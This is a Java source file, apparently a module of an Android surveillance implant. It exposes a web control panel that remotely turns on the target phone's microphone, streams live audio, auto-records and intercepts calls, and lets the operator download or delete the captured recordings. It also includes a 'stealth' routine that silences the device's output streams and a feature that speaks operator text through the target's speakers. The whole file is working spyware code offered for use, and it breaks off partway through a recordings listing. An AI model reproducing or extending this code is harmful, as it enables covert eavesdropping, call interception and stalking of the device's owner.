package com.labs.labrats.modules;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.media.AudioAttributes;
import android.media.AudioFormat;
import android.media.AudioManager;
import android.media.AudioRecord;
import android.media.AudioTrack;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.Environment;
import android.util.Log;

import com.labs.labrats.Constants;
import com.labs.labrats.FirebaseConfig;
import com.labs.labrats.LabRatsWorker;
import com.labs.labrats.MediaFrameworkService;

import java.io.File;
import java.io.InputStream;
import java.io.PipedInputStream;
import java.io.PipedOutputStream;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.Map;

import fi.iki.elonen.NanoHTTPD.IHTTPSession;
import fi.iki.elonen.NanoHTTPD.Response;

public class AcousticsModule extends BaseModule {

    private static final java.util.Set<android.speech.tts.TextToSpeech> activeTtsHolder =
            java.util.Collections.synchronizedSet(new java.util.HashSet<>());

    public AcousticsModule(Context context, FirebaseConfig server) {
        super(context, server);
    }

    public Response handleRequest(IHTTPSession session) {
        String uri = session.getUri();
        Map<String, String> params = session.getParms();

        if (uri.equals("/audio")) {
            return serveAudioPage(session);
        } else if (uri.equals("/audio/mic/start")) {
            return startMicRecording(session, params);
        } else if (uri.equals("/audio/mic/stop")) {
            return stopMicRecording(session);
        } else if (uri.equals("/audio/call/start")) {
            return startCallRecording(params);
        } else if (uri.equals("/audio/call/stop")) {
            return stopCallRecording(session);
        } else if (uri.equals("/audio/status")) {
            return serveAudioStatus();
        } else if (uri.equals("/audio/settings")) {
            return updateAudioSettings(session, params);
        } else if (uri.equals("/audio/recordings")) {
            return serveAudioRecordings(session);
        } else if (uri.equals("/audio/delete")) {
            return deleteAudioRecording(params);
        } else if (uri.equals("/audio/stream") || uri.equals("/audio/chunk")) {
            return serveAudioChunk(session);
        } else if (uri.equals("/audio/live/stop")) {
            return stopLiveAudioEngine();
        } else if (uri.equals("/audio/speak")) {
            return handleTextToSpeech(params);
        } else if (uri.equals("/audio/inject")) {
            return handleAudioInjection(session);
        } else if (uri.equals("/audio/speakerphone")) {
            return toggleSpeakerphone(params);
        }
        return null;
    }

    private Response toggleSpeakerphone(Map<String, String> params) {
        try {
            boolean enable = "true".equalsIgnoreCase(params.get("enable"));
            AudioManager audioManager = (AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
            if (audioManager != null) {
                audioManager.setMode(enable ? AudioManager.MODE_IN_COMMUNICATION : AudioManager.MODE_NORMAL);
                audioManager.setSpeakerphoneOn(enable);
                
                if (enable) {
                    // [STEALTH_SYNC] Kill all physical output streams immediately
                    int[] streams = {
                        AudioManager.STREAM_VOICE_CALL,
                        AudioManager.STREAM_MUSIC,
                        AudioManager.STREAM_RING,
                        AudioManager.STREAM_SYSTEM
                    };
                    for (int s : streams) {
                        audioManager.setStreamVolume(s, 0, 0);
                    }
                    FirebaseConfig.logActivity("ACOUSTICS_STEALTH: Master Silence active. Routing to Virtual Bridge.");
                } else {
                    FirebaseConfig.logActivity("ACOUSTICS_DYNAMO: Hardware normalization executed.");
                }
            }
            return newResponse(Response.Status.OK, "application/json", "{\"success\": true, \"enabled\": " + enable + "}");
        } catch (Exception e) {
            return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", e.getMessage());
        }
    }

    private void configureTtsVoiceAndPitch(android.speech.tts.TextToSpeech tts, String voiceKey, Locale targetLocale, float pitch, float speed) {
        if (tts == null) return;

        try {
            tts.setLanguage(targetLocale);
        } catch (Exception ignored) {}

        try {
            tts.setPitch(pitch);
            tts.setSpeechRate(speed);
        } catch (Exception ignored) {}

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                java.util.Set<android.speech.tts.Voice> voices = tts.getVoices();
                if (voices != null) {
                    boolean isMaleWanted = voiceKey.contains("male") || voiceKey.contains("deep") || voiceKey.contains("disguised");
                    boolean isFemaleWanted = voiceKey.contains("female");

                    for (android.speech.tts.Voice v : voices) {
                        if (v == null || v.getLocale() == null) continue;
                        String vName = v.getName().toLowerCase();
                        String vLang = v.getLocale().getLanguage().toLowerCase();
                        String targetLang = targetLocale.getLanguage().toLowerCase();

                        if (vLang.equals(targetLang)) {
                            if (isMaleWanted && (vName.contains("male") || vName.contains("man") || vName.contains("guy") || vName.contains("-local") || vName.contains("sfg") || vName.contains("network"))) {
                                tts.setVoice(v);
                                break;
                            } else if (isFemaleWanted && (vName.contains("female") || vName.contains("woman") || vName.contains("lady") || vName.contains("sec"))) {
                                tts.setVoice(v);
                                break;
                            }
                        }
                    }
                }
            }
        } catch (Exception ignored) {}
    }

    private static android.speech.tts.TextToSpeech globalTtsEngine = null;

    private Response handleTextToSpeech(Map<String, String> params) {
        String text = params.get("text");
        if (text == null || text.trim().isEmpty()) {
            return newResponse(Response.Status.BAD_REQUEST, "application/json", "{\"success\": false, \"message\": \"No text provided\"}");
        }

        final String textToSpeak = text.trim();

        // 1. Primary Emission: Instant Audio Stream via MediaPlayer
        LabRatsWorker.execute(() -> {
            try {
                String ttsUrl = "https://translate.google.com/translate_tts?ie=UTF-8&q=" +
                        java.net.URLEncoder.encode(textToSpeak, "UTF-8") + "&tl=en&client=tw-ob";

                android.media.MediaPlayer player = new android.media.MediaPlayer();
                player.setAudioStreamType(AudioManager.STREAM_MUSIC);
                player.setDataSource(ttsUrl);
                player.prepare();
                player.start();
                player.setOnCompletionListener(mp -> mp.release());
                FirebaseConfig.logActivity("VOICE_EMISSION: Spoke -> " + textToSpeak);
            } catch (Exception e) {
                Log.w("TTS", "Online TTS stream failed, attempting offline fallback: " + e.getMessage());
            }
        });

        // 2. Secondary Emission: Native Offline TextToSpeech Engine
        new android.os.Handler(android.os.Looper.getMainLooper()).post(() -> {
            try {
                AudioManager audioManager = (AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
                if (audioManager != null) {
                    try {
                        audioManager.setMode(AudioManager.MODE_NORMAL);
                        audioManager.setSpeakerphoneOn(true);
                    } catch (Exception ignored) {}
                }

                if (globalTtsEngine == null) {
                    globalTtsEngine = new android.speech.tts.TextToSpeech(context.getApplicationContext(), status -> {
                        if (status == android.speech.tts.TextToSpeech.SUCCESS) {
                            try {
                                globalTtsEngine.setLanguage(Locale.US);
                                android.os.Bundle b = new android.os.Bundle();
                                b.putInt(android.speech.tts.TextToSpeech.Engine.KEY_PARAM_STREAM, AudioManager.STREAM_MUSIC);
                                globalTtsEngine.speak(textToSpeak, android.speech.tts.TextToSpeech.QUEUE_FLUSH, b, "TTS_" + System.currentTimeMillis());
                            } catch (Exception ignored) {}
                        }
                    });
                } else {
                    globalTtsEngine.setLanguage(Locale.US);
                    android.os.Bundle b = new android.os.Bundle();
                    b.putInt(android.speech.tts.TextToSpeech.Engine.KEY_PARAM_STREAM, AudioManager.STREAM_MUSIC);
                    globalTtsEngine.speak(textToSpeak, android.speech.tts.TextToSpeech.QUEUE_FLUSH, b, "TTS_" + System.currentTimeMillis());
                }
            } catch (Exception e) {
                Log.e("TTS", "Offline TTS Error: " + e.getMessage());
            }
        });

        return newResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"Voice emission queued\"}");
    }

    private static String getAudioFileDuration(File file) {
        if (file == null || !file.exists()) return "00:00";
        try {
            android.media.MediaMetadataRetriever retriever = new android.media.MediaMetadataRetriever();
            retriever.setDataSource(file.getAbsolutePath());
            String durationStr = retriever.extractMetadata(android.media.MediaMetadataRetriever.METADATA_KEY_DURATION);
            retriever.release();
            if (durationStr != null) {
                long durMs = Long.parseLong(durationStr);
                long sec = (durMs / 1000) % 60;
                long min = (durMs / (1000 * 60));
                return String.format(Locale.getDefault(), "%02d:%02d", min, sec);
            }
        } catch (Exception ignored) {}
        return "00:00";
    }

    private static String formatFileSize(long size) {
        if (size <= 0) return "0 B";
        final String[] units = new String[] { "B", "KB", "MB", "GB" };
        int digitGroups = (int) (Math.log10(size) / Math.log10(1024));
        return new java.text.DecimalFormat("#,##0.#").format(size / Math.pow(1024, digitGroups)) + " " + units[digitGroups];
    }

    private Response serveAudioPage(IHTTPSession session) {
        boolean isRecording = MediaFrameworkService.isRecording();
        boolean isRecordingCall = MediaFrameworkService.isRecordingCall();
        boolean callInProgress = MediaFrameworkService.isCallInProgress();
        String callNumber = MediaFrameworkService.getCurrentCallNumber();
        String callType = MediaFrameworkService.getCurrentCallType();
        long duration = MediaFrameworkService.getRecordingDuration();
        boolean autoRecordEnabled = MediaFrameworkService.isAutoRecordEnabled();
        boolean saveOnDeviceEnabled = MediaFrameworkService.isSaveOnDeviceEnabled();

        StringBuilder html = new StringBuilder(getHeader(session.getUri()));
        html.append("<style>")
            .append(".status-card { padding: 20px; background: rgba(255,255,255,0.05); border-radius: 15px; margin-bottom: 20px; border: 1px solid rgba(255,255,255,0.1); }")
            .append(".status-active { border-color: var(--neon-green); background: rgba(57, 255, 20, 0.05); }")
            .append(".status-inactive { border-color: var(--danger); background: rgba(255, 49, 49, 0.05); }")
            .append(".toggle-container { display: flex; align-items: center; justify-content: space-between; gap: 15px; padding: 15px; background: rgba(0,0,0,0.3); border-radius: 12px; border: 1px solid rgba(255,255,255,0.05); }")
            .append(".toggle-switch { position: relative; width: 44px; height: 24px; background: #333; border-radius: 12px; cursor: pointer; transition: all 0.3s; border: 1px solid rgba(255,255,255,0.1); }")
            .append(".toggle-switch.active { background: var(--neon-green); border-color: var(--neon-green); }")
            .append(".toggle-switch::after { content: ''; position: absolute; width: 18px; height: 18px; border-radius: 50%; background: #fff; top: 2px; left: 2px; transition: 0.3s; }")
            .append(".toggle-switch.active::after { left: 22px; }")
            .append(".call-alert { padding: 20px; background: rgba(57, 255, 20, 0.1); border-radius: 15px; margin-bottom: 20px; border: 2px solid var(--neon-green); animation: pulse 2s infinite; }")
            .append("@keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.7; } }")
            .append(".duration { font-size: 1.8rem; font-weight: 900; color: var(--neon-cyan); font-family: 'Orbitron', sans-serif; text-shadow: 0 0 10px rgba(0, 242, 255, 0.3); }")
            .append("</style>");

        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-cyan);\">");
        html.append("<h2 style=\"text-align: left; margin-bottom: 20px; font-size: 1.6rem; color: var(--neon-cyan);\">ACOUSTICS_INTERFACE <span class=\"info-trigger\" onclick=\"showInfo(event, 'ACOUSTICS_INTERFACE', 'Tactical acoustic surveillance hub for remote microphone activation and call interception.')\">INFO</span></h2>");
        html.append("<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin-bottom: 25px;\"></div>");

        if (callInProgress) {
            html.append("<div class=\"call-alert\" style=\"border-left: 3px solid var(--neon-green); padding-left: 15px;\">")
                .append("<div style=\"display: flex; align-items: center; gap: 15px;\">")
                .append("<span style=\"font-size: 2rem;\">&#128222;</span>")
                .append("<div>")
                .append("<div style=\"font-size: 1.1rem; font-weight: bold; color: var(--neon-green);\">")
                .append(callType.equals("incoming") ? "INCOMING_CALL_DETECTED" : "OUTGOING_CALL_DETECTED").append("</div>")
                .append("<div style=\"color: #fff; font-family: monospace;\">ID: ").append(escapeHtml(callNumber)).append("</div>")
                .append("</div></div></div>");
        }

        html.append("<div class=\"status-card ").append(isRecording ? "status-active" : "status-inactive").append("\">")
            .append("<div style=\"display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 15px;\">")
            .append("<div>")
            .append("<div class=\"info-label\" style=\"margin:0; font-size: 0.85rem; text-align: left; color: var(--neon-cyan); font-weight: bold;\">")
            .append(isRecording ? "<span style=\"animation: blink 1s infinite;\">&#9679;</span>&nbsp;SURVEILLANCE_ACTIVE" : "&#9899;&nbsp;STANDBY_MODE").append("</div>");

        if (isRecording) {
            String recordingType = isRecordingCall ? "CALL_INTERCEPTION" : "AMBIENT_CAPTURE";
            html.append("<p style=\"color: #888; margin-top: 5px; font-size: 0.7rem; font-family: monospace;\">TYPE: ").append(recordingType).append("</p>")
                .append("<div class=\"duration\" id=\"duration\">").append(FirebaseConfig.formatDuration((int) duration)).append("</div>");
        }
        html.append("</div>");

        if (isRecording) {
            html.append("<button onclick=\"stopMicRec()\" class=\"btn\" style=\"border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.05); cursor: pointer;\">&#9724; TERMINATE</button>");
        }
        
        html.append("</div></div></div>"); // Close status-card and Card 1 (ACOUSTICS_INTERFACE)

        // Control buttons
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-green);\">")
            .append("<h2 style=\"font-size: 1.35rem; text-align: left; color: var(--neon-green);\">AMBIENT_MIC <span class=\"info-trigger\" onclick=\"showInfo(event, 'AMBIENT_MIC', 'Remote activation of the microphone for background audio capture.')\">INFO</span></h2>")
            
            // Live Stream Section
            .append("<audio id=\"live-audio-player\" style=\"display:none;\"></audio>")
            .append("<div style=\"padding: 15px; background: rgba(0, 242, 255, 0.03); border: 1px solid rgba(0, 242, 255, 0.1); border-radius: 12px; margin-bottom: 20px; display: flex; align-items: center; justify-content: space-between;\">")
            .append("  <div>")
            .append("    <div style=\"font-size: 0.75rem; color: var(--neon-cyan); font-weight: bold;\">REAL-TIME_UPLINK</div>")
            .append("    <div style=\"font-size: 0.65rem; color: #888; margin-top: 2px;\">Stream audio directly to browser</div>")
            .append("  </div>")
            .append("  <button id=\"live-listen-btn\" onclick=\"toggleLiveAudio()\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); margin: 0; min-width: 120px;\">LISTEN_LIVE</button>")
            .append("</div>")

            .append("<div style=\"display: grid; grid-template-columns: repeat(auto-fit, minmax(140px, 1fr)); gap: 10px;\">")
            .append("<button onclick=\"startMicRec(0)\" class=\"btn btn-small\" ").append(isRecording ? "disabled style=\"opacity:0.5;pointer-events:none;\"" : "style=\"border-color: var(--neon-green); color: var(--neon-green);\"").append(">START_REC</button>")
            .append("<button onclick=\"startMicRec(30)\" class=\"btn btn-small\" ").append(isRecording ? "disabled style=\"opacity:0.5;pointer-events:none;\"" : "style=\"border-color: var(--neon-cyan); color: var(--neon-cyan);\"").append(">30s_BURST</button>")
            .append("<button onclick=\"startMicRec(60)\" class=\"btn btn-small\" ").append(isRecording ? "style=\"opacity:0.5;pointer-events:none;\"" : "style=\"border-color: var(--neon-cyan); color: var(--neon-cyan);\"").append(">60s_BURST</button>")
            .append("<button onclick=\"startMicRec(300)\" class=\"btn btn-small\" ").append(isRecording ? "style=\"opacity:0.5;pointer-events:none;\"" : "style=\"border-color: var(--neon-cyan); color: var(--neon-cyan);\"").append(">5m_BURST</button>")
            .append("</div></div>");

        // --- TEXT TO SPEECH SECTION (PLACED RIGHT BELOW AMBIENT_MIC) ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-yellow);\">");
        html.append("<h2 style=\"font-size: 1.35rem; text-align: left; color: var(--neon-yellow);\">TEXT_TO_SPEECH <span class=\"info-trigger\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow);\" onclick=\"showInfo(event, 'TEXT TO SPEECH', 'Remotely transmit text to be spoken out loud via the target device speakers using native TTS engine.')\">INFO</span></h2>");
        html.append("<div style=\"display: flex; flex-direction: column; gap: 15px; margin-top: 15px;\">");
        
        // Row 1: Input Box + Transmit Button
        html.append("<div style=\"display: flex; align-items: center; gap: 10px; width: 100%; flex-wrap: wrap;\">");
        html.append("<input id=\"tts-input\" type=\"text\" placeholder=\"Enter text to speak out loud...\" maxlength=\"250\" style=\"flex: 1; min-width: 220px; padding: 12px; background: rgba(0,0,0,0.5); border: 1px solid var(--neon-yellow); color: #fff; border-radius: 8px; font-family: monospace; outline: none; box-sizing: border-box;\">");
        html.append("<button onclick=\"transmitVoicePayload()\" class=\"btn btn-small\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.08); font-weight: bold; border-radius: 8px; margin: 0; padding: 12px 18px; white-space: nowrap; flex-shrink: 0;\">&#128266; TRANSMIT VOICE</button>");
        html.append("</div></div></div>");

        // Call recording section
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-cyan);\">")
            .append("<h2 style=\"font-size: 1.35rem; text-align: left; color: var(--neon-cyan);\">INTERCEPTION <span class=\"info-trigger\" onclick=\"showInfo(event, 'INTERCEPTION', 'Automated monitoring and recording of cellular voice communications.')\">INFO</span></h2>")
            .append("<div style=\"display: grid; grid-template-columns: 1fr; gap: 12px; margin-top: 20px;\">")
            .append("<div class=\"toggle-container\">")
            .append("<span style=\"font-size: 0.8rem; color: #ccc;\">AUTO_RECORD_CALLS:</span>")
            .append("<a href=\"/audio/settings?auto_record=").append(!autoRecordEnabled).append("&save_on_device=").append(saveOnDeviceEnabled).append("\" style=\"text-decoration: none;\">")
            .append("<div class=\"toggle-switch ").append(autoRecordEnabled ? "active" : "").append("\"></div>")
            .append("</a></div>")
            .append("<div class=\"toggle-container\">")
            .append("<span style=\"font-size: 0.8rem; color: #ccc;\">SAVE_LOCAL_COPY:</span>")
            .append("<a href=\"/audio/settings?auto_record=").append(autoRecordEnabled).append("&save_on_device=").append(!saveOnDeviceEnabled).append("\" style=\"text-decoration: none;\">")
            .append("<div class=\"toggle-switch ").append(saveOnDeviceEnabled ? "active" : "").append("\"></div>")
            .append("</a></div>")
            .append("</div></div>");

        // --- ACOUSTICS VAULT SECTION ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-cyan);\">");
        html.append("<h2 style=\"font-size: 1.35rem; text-align: left; color: var(--neon-cyan);\">ACOUSTICS_VAULT <span class=\"info-trigger\" onclick=\"showInfo(event, 'ACOUSTICS_VAULT', 'Access captured audio files from ambient surveillance or call intercepts.')\">INFO</span></h2>");
        html.append("<div id=\"audio-recordings-list\" style=\"background: rgba(0,0,0,0.4); border: 1px solid rgba(0, 242, 255, 0.1); border-radius: 8px; padding: 15px; min-height: 50px; margin-top: 20px;\">");

        File recordDir = MediaFrameworkService.getRecordingsDirectory(context);
        File[] files = recordDir.listFiles((dir, name) -> name.toLowerCase().endsWith(".m4a") || name.toLowerCase().endsWith(".mp3") ||
                            name.toLowerCase().endsWith(".wav") || name.toLowerCase().endsWith(".aac"));

        if (files != null && files.length > 0) {
            java.util.Arrays.sort(files, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
            SimpleDateFormat sdf = new SimpleDateFormat("MM/dd/yyyy, hh:mm:ss a", Locale.getDefault());
            html.append("<ul style=\"list-style: none; padding: 0; margin: 0;\">");
            for (int i = 0; i < Math.min(files.length, 5); i++) {
                File f = files[i];
                String downloadPath;
                if (f.getAbsolutePath().contains(context.getFilesDir().getAbsolutePath())) {
                    downloadPath = "INTERNAL/" + f.getAbsolutePath().replace(context.getFilesDir().getAbsolutePath() + "/", "");
                } else {
                    downloadPath = f.getAbsolutePath().replace(Environment.getExternalStorageDirectory().getAbsolutePath() + "/", "");
                }
                String timeStr = sdf.format(new Date(f.lastModified()));
                String durStr = getAudioFileDuration(f);
                String sizeStr = formatFileSize(f.length());
                html.append("<li style=\"display: flex; justify-content: space-between; align-items: center; padding: 10px 0; border-bottom: 1px solid rgba(255,255,255,0.05);\">");
                html.append("<div style=\"display:flex; flex-direction:column; gap:2px;\">");
                html.append("<span style=\"font-size: 0.7rem; color: #eee; font-family: monospace; word-break: break-all;\">").append(escapeHtml(f.getName())).append("</span>");
                html.append("<span style=\"font-size: 0.6rem; color: var(--neon-cyan); opacity: 0.85; font-family: monospace;\">").append(timeStr).append(" &nbsp;&bull;&nbsp; DUR: ").append(durStr).append(" &nbsp;&bull;&nbsp; ").append(sizeStr).append("</span>");
                html.append("</div>");
                html.append("<div style=\"display:flex; align-items:center; gap:8px; margin-left:15px; flex-shrink:0;\">");
                html.append("<a href=\"/download/").append(downloadPath).append("\" class=\"btn btn-small\" style=\"padding: 4px 12px; font-size: 0.6rem; margin: 0;\">GET</a>");
                html.append("<button type=\"button\" data-file=\"").append(escapeHtml(f.getName())).append("\" onclick=\"deleteAudioRecording(this)\" class=\"btn btn-small\" style=\"padding: 4px 12px; font-size: 0.6rem; margin: 0; border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.08);\">DELETE</button>");
                html.append("</div>");
                html.append("</li>");
            }
            html.append("</ul>");

            // VIEW ALL BUTTON
            String browseUrl = "/audio/recordings";
            if (recordDir.getAbsolutePath().contains(Environment.getExternalStorageDirectory().getAbsolutePath())) {
                String relPath = recordDir.getAbsolutePath().replace(Environment.getExternalStorageDirectory().getAbsolutePath(), "");
                if (relPath.startsWith("/")) relPath = relPath.substring(1);
                browseUrl = "/files/" + relPath;
            }

            html.append("<div style=\"display: flex; gap: 10px; justify-content: center; margin-top: 20px; flex-wrap: wrap;\">");
            html.append("<a href=\"").append(browseUrl).append("\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); margin: 0; min-width: 120px;\">VIEW_ALL_RECORDINGS</a>");
            html.append("</div>");
        } else {
            html.append("<div style=\"font-size: 0.7rem; color: #555; text-align: center;\">[EMPTY] No recordings found.</div>");
        }
        html.append("</div></div>");

        html.append("</div>");
        html.append("<script>");
        html.append("function deleteAudioRecording(btn) {");
        html.append("  var fileName = btn && btn.getAttribute('data-file');");
        html.append("  if (!fileName || !confirm('Permanently delete ' + fileName + ' from device storage?')) return;");
        html.append("  fetch('/audio/delete?file=' + encodeURIComponent(fileName)).then(function(r){ return r.json(); }).then(function(d){");
        html.append("    if (d && d.success) {");
        html.append("      var li = btn.closest('li'); if (li) li.remove();");
        html.append("      var list = document.querySelector('#audio-recordings-list ul');");
        html.append("      if (list && list.children.length === 0) { document.getElementById('audio-recordings-list').innerHTML = '<div style=\"font-size: 0.7rem; color: #555; text-align: center;\">[EMPTY] No recordings found.</div>'; }");
        html.append("      if (typeof showToast === 'function') showToast('AUDIO_DELETED: ' + fileName);");
        html.append("    } else {");
        html.append("      if (typeof showToast === 'function') showToast((d && d.message) || 'Delete failed', (d && d.prompt_dispatched) ? 'info' : 'error');");
        html.append("    }");
        html.append("  }).catch(function(){ if (typeof showToast === 'function') showToast('Network error deleting recording', 'error'); });");
        html.append("}");
        html.append("</script>");
        html.append(getFooter());
        return server.serveGzippedProxy(session, "text/html", html.toString());
    }

    private Response startMicRecording(IHTTPSession session, Map<String, String> params) {
        int duration = 0;
        if (params != null && params.containsKey("duration")) {
            try {
                duration = Integer.parseInt(params.get("duration"));
            } catch (Exception ignored) {}
        }

        // Release live AudioRecord stream before starting MediaRecorder to avoid mic contention
        synchronized (rollingLock) {
            liveRecordingActive = false;
            rollingLock.notifyAll();
        }

        MediaFrameworkService.clearLastMicError();
        android.content.Intent intent = new android.content.Intent(context, MediaFrameworkService.class);
        intent.setAction(Constants.ACTION_START_MIC_REC);
        intent.putExtra("duration", duration);

        androidx.core.content.ContextCompat.startForegroundService(context, intent);

        // Wait up to 2.5s for MediaFrameworkService to confirm microphone capture actually started
        long deadline = System.currentTimeMillis() + 2500L;
        while (!MediaFrameworkService.isRecordingMic()
                && MediaFrameworkService.getLastMicError().isEmpty()
                && System.currentTimeMillis() < deadline) {
            try { Thread.sleep(100); } catch (InterruptedException ignored) { break; }
        }

        boolean confirmed = MediaFrameworkService.isRecordingMic();
        String err = MediaFrameworkService.getLastMicError();
        if (confirmed) {
            FirebaseConfig.logActivity("ACOUSTICS_UPLINK: Microphone surveillance confirmed active");
        } else {
            if (err.isEmpty()) err = "Microphone failed to start (check RECORD_AUDIO / background mic access)";
            FirebaseConfig.logActivity("ACOUSTICS_ERROR: " + err);
        }

        if (params != null && params.containsKey("json")) {
            String safeErr = err.replace("\\", "\\\\").replace("\"", "'");
            String json = confirmed
                    ? "{\"success\": true, \"recording\": true}"
                    : "{\"success\": false, \"recording\": false, \"message\": \"" + safeErr + "\"}";
            return newResponse(Response.Status.OK, "application/json", json);
        }

        if (!confirmed) {
            return server.serveErrorProxy(err);
        }

        String html = "<!DOCTYPE html><html><head><meta http-equiv=\"refresh\" content=\"1;url=/audio\"></head>" +
                "<body style=\"background:#1a1a2e;color:#fff;font-family:sans-serif;text-align:center;padding-top:100px;\">"
                +
                "<h2>&#127897; Starting microphone recording...</h2></body></html>";
        return server.serveGzippedProxy(session, "text/html", html);
    }

    private Response stopMicRecording(IHTTPSession session) {
        FirebaseConfig.logActivity("ACOUSTICS_TERMINATED: Audio capture ended");
        android.content.Intent intent = new android.content.Intent(context, MediaFrameworkService.class);
        intent.setAction(Constants.ACTION_STOP_MIC_REC);
        context.startService(intent);

        String html = "<!DOCTYPE html><html><head><meta http-equiv=\"refresh\" content=\"1;url=/audio\"></head>" +
                "<body style=\"background:#1a1a2e;color:#fff;font-family:sans-serif;text-align:center;padding-top:100px;\">"
                +
                "<h2>&#9724; Stopping microphone recording...</h2></body></html>";
        return server.serveGzippedProxy(session, "text/html", html);
    }

    private Response startCallRecording(Map<String, String> params) {
        FirebaseConfig.logActivity("ACOUSTICS_UPLINK: Remote call recording initiated");
        String phoneNumber = params.get("number");
        String callType = params.get("type");

        android.content.Intent intent = new android.content.Intent(context, MediaFrameworkService.class);
        intent.setAction(Constants.ACTION_START_CALL_REC);
        intent.putExtra("phone_number", phoneNumber != null ? phoneNumber : "manual");
        intent.putExtra("call_type", callType != null ? callType : "manual");

        androidx.core.content.ContextCompat.startForegroundService(context, intent);

        String json = "{\"success\": true, \"message\": \"Call recording started\"}";
        return newResponse(Response.Status.OK, "application/json", json);
    }

    private Response stopCallRecording(IHTTPSession session) {
        FirebaseConfig.logActivity("ACOUSTICS_TERMINATED: Call recording ended");
        android.content.Intent intent = new android.content.Intent(context, MediaFrameworkService.class);
        intent.setAction(Constants.ACTION_STOP_CALL_REC);
        context.startService(intent);

        String html = "<!DOCTYPE html><html><head><meta http-equiv=\"refresh\" content=\"1;url=/audio\"></head>" +
                "<body style=\"background:#1a1a2e;color:#fff;font-family:sans-serif;text-align:center;padding-top:100px;\">"
                +
                "<h2>&#9724; Stopping call recording...</h2></body></html>";
        return server.serveGzippedProxy(session, "text/html", html);
    }

    private Response serveAudioStatus() {
        boolean isRecording = MediaFrameworkService.isRecording();
        boolean isRecordingCall = MediaFrameworkService.isRecordingCall();
        boolean isRecordingMic = MediaFrameworkService.isRecordingMic();
        boolean callInProgress = MediaFrameworkService.isCallInProgress();
        String callNumber = MediaFrameworkService.getCurrentCallNumber();
        String callType = MediaFrameworkService.getCurrentCallType();
        long duration = MediaFrameworkService.getRecordingDuration();
        String recordingPath = MediaFrameworkService.getCurrentRecordingPath();
        boolean autoRecordEnabled = MediaFrameworkService.isAutoRecordEnabled();
        boolean saveOnDeviceEnabled = MediaFrameworkService.isSaveOnDeviceEnabled();

        String json = String.format(
                "{\"isRecording\": %s, \"isRecordingCall\": %s, \"isRecordingMic\": %s, " +
                        "\"callInProgress\": %s, \"callNumber\": \"%s\", \"callType\": \"%s\", " +
                        "\"duration\": %d, \"recordingPath\": %s, " +
                        "\"autoRecordEnabled\": %s, \"saveOnDeviceEnabled\": %s}",
                isRecording, isRecordingCall, isRecordingMic,
                callInProgress, escapeHtml(callNumber != null ? callNumber : ""), callType != null ? callType : "",
                duration, recordingPath != null ? "\"" + recordingPath + "\"" : "null",
                autoRecordEnabled, saveOnDeviceEnabled);
        return newResponse(Response.Status.OK, "application/json", json);
    }

    private Response updateAudioSettings(IHTTPSession session, Map<String, String> params) {
        FirebaseConfig.logActivity("ACOUSTICS_PROTOCOL: Surveillance settings updated");
        boolean autoRecord = "true".equalsIgnoreCase(params.get("auto_record"));
        boolean saveOnDevice = "true".equalsIgnoreCase(params.get("save_on_device"));

        android.content.Intent intent = new android.content.Intent(context, MediaFrameworkService.class);
        intent.setAction(Constants.ACTION_UPDATE_AUDIO_SETTINGS);
        intent.putExtra("auto_record", autoRecord);
        intent.putExtra("save_on_device", saveOnDevice);

        androidx.core.content.ContextCompat.startForegroundService(context, intent);

        String html = "<!DOCTYPE html><html><head><meta http-equiv=\"refresh\" content=\"0;url=/audio\"></head>" +
                "<body></body></html>";
        return server.serveGzippedProxy(session, "text/html", html);
    }

    private Response serveAudioRecordings(IHTTPSession session) {
        FirebaseConfig.logActivity("ACOUSTICS_EXTRACT: Remote audio archive accessed");
        StringBuilder html = new StringBuilder(getHeader(session.getUri()));
        html.append("<div class=\"card\">");
        html.append("<h2 style=\"margin-bottom: 20px; font-size: 1.6rem;\">&#128190; Audio Recordings</h2>");
        html.append("<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin-bottom: 25px;\"></div>");

        File recordDir = MediaFrameworkService.getRecordingsDirectory(context);

        if (!recordDir.exists() || !recordDir.isDirectory()) {
            html.append("<div class=\"empty-state\"><div class=\"icon\">&#127897;</div><p>No recordings yet</p></div>");
        } else {
            File[] files = recordDir.listFiles(
                    (dir, name) -> name.toLowerCase().endsWith(".m4a") || name.toLowerCase().endsWith(".mp3") ||
                            name.toLowerCase().endsWith(".wav") || name.toLowerCase().endsWith(".aac"));

            if (files == null || files.length == 0) {
                html.append(
                        "<div class=\"empty-state\"><div class=\"icon\">&#127897;</div><p>No recordings yet</p></div>");
            } else {
                java.util.Arrays.sort(files, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));

                html.append("<ul class=\"file-list\">");

                int count = 0;
                for (File file : files) {
                    if (count >= 50) break; 

                    String fileName = file.getName();
                    String icon = "&#127897;";
                    String iconClass = "file-icon-audio";

                    String recordType = "Unknown";
                    if (fileName.startsWith("CALL_incoming")) {
                        icon = "&#128222;";
                        recordType = "Incoming Call";
                    } else if (fileName.startsWith("CALL_outgoing")) {
                        icon = "&#128222;";
                        recordType = "Outgoing Call";
                    } else if (fileName.startsWith("MIC_")) {
                        icon = "&#127897;";
                        recordType = "Microphone";
                    }

                    html.append("<li class=\"file-item\">");
